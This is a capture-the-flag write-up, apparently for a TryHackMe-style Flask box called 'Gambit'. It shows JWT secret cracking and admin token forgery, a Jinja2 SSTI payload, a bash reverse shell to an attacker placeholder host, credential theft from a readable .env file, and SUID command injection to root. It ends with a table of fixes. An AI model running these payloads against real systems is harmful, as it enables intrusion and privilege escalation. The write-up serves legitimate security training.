# Gambit - Writeup

Magnus hired Hikaru to rebuild the platform in Flask after the Checkmate breach. It's not much better.

## Task 1: Recon

### Nmap
```bash
nmap -sC -sV -oN nmap.txt <TARGET>
```
- Port 22: OpenSSH
- Port 80: Apache (reverse-proxying a Flask app)

### Poking around
- `/robots.txt` lists `/admin`, `/api/v1/`, and `/static/dev/`
- `/about` mentions Hikaru Consulting and the tech stack
- Flask behind Apache + gunicorn

---

## Task 2: JWT forgery

### Register and grab a token
```bash
curl -s -c cookies.txt -X POST http://<TARGET>/register \
  -d 'username=attacker&password=attacker'

curl -s -c cookies.txt -X POST http://<TARGET>/login \
  -d 'username=attacker&password=attacker' -L

cat cookies.txt
```
The `session` cookie is a JWT.

### Decode it
```bash
echo '<JWT>' | cut -d. -f1,2 | tr '_-' '/+' | base64 -d 2>/dev/null
```
Header: `{"typ":"JWT","alg":"HS256"}`
Payload: `{"sub":"attacker","role":"player","iat":...,"exp":...}`

### Crack the secret
```bash
# jwt_tool
jwt_tool <JWT> -C -d /usr/share/wordlists/rockyou.txt

# or hashcat
echo '<JWT>' > token.txt
hashcat -a 0 -m 16500 token.txt /usr/share/wordlists/rockyou.txt
```
Secret is `gambit`. It's in rockyou around line 7000, cracks in seconds.

### Forge an admin token
```python
import jwt, datetime
print(jwt.encode(
    {"sub": "attacker", "role": "admin",
     "iat": datetime.datetime.utcnow(),
     "exp": datetime.datetime.utcnow() + datetime.timedelta(hours=12)},
    "gambit", algorithm="HS256"
))
```
Set this as the `session` cookie. `/admin` loads.

---

## Task 3: Jinja2 SSTI to RCE

The admin panel has a "compose announcement" form that passes your input straight to `render_template_string()`.

### Confirm
Submit `{{ 7*7 }}`. The preview shows `49`. That's SSTI.

### Get a shell
Standard Jinja2 gadget:
```
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```
Returns: `uid=998(gambit) gid=998(gambit) groups=998(gambit)`

Reverse shell (start `nc -lnvp 4444` first):
```
{{ cycler.__init__.__globals__.os.popen('bash -c "bash -i >& /dev/tcp/<ATTACKER>/4444 0>&1"').read() }}
```

You land as `gambit`.

---

## Task 4: Lateral move to magnus

Can't read Magnus's home dir, but `/opt/gambit/` is accessible.

```bash
ls -la /opt/gambit/
# .env  gambit-analyze
cat /opt/gambit/.env
```
```
JWT_SECRET=gambit
DB_PATH=/var/www/gambit/db/gambit.db
SSH_DEPLOY_USER=magnus
SSH_DEPLOY_PASS=R00k_Sacr1f1ce!
```
The `.env` is mode `640`, `root:gambit`. We're in the gambit group, so we can read it.

### SSH in
```bash
ssh magnus@<TARGET>
# password: R00k_Sacr1f1ce!
cat ~/user.txt
# THM{j0t-th3-secret}
```

---

## Task 5: SUID command injection to root

```bash
find / -perm -4000 -type f 2>/dev/null
```
`/opt/gambit/gambit-analyze` stands out.

```bash
ls -la /opt/gambit/gambit-analyze
# -rwsr-x--- 1 root magnus  ...  /opt/gambit/gambit-analyze
strings /opt/gambit/gambit-analyze | grep -E 'echo|stockfish|tail'
```
The binary builds a shell command with `snprintf`, plugging `argv[1]` directly into the string, and passes it to `system()`. It also calls `setuid(0)` before that, so the shell inherits root.

### Inject
```bash
/opt/gambit/gambit-analyze '1;/bin/bash -p #'
```
The `#` comments out the trailing `| tail` pipe so you get a clean interactive shell.

```bash
# id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/root.txt
THM{ch3ckm4t3_2_p4ssed_p4wn}
```

---

## Task 6: What went wrong

| What Hikaru did | What he should have done |
|---------|-----|
| Hard-coded JWT secret `"gambit"` | Use a long random key, keep it out of the repo |
| Called `render_template_string()` on user input | Use a fixed template with safe variable substitution |
| Made `.env` group-readable | `chmod 600`, root-only |
| Put Magnus's SSH password in `.env` in plaintext | SSH keys, or at least a separate deploy user |
| SUID binary that passes user input to `system()` | Drop SUID, use `execv()` with a hardcoded argv |

---

## Cleanup

```bash
# as root, before you leave
passwd magnus           # rotate
chmod 600 /opt/gambit/.env
chmod u-s /opt/gambit/gambit-analyze
```
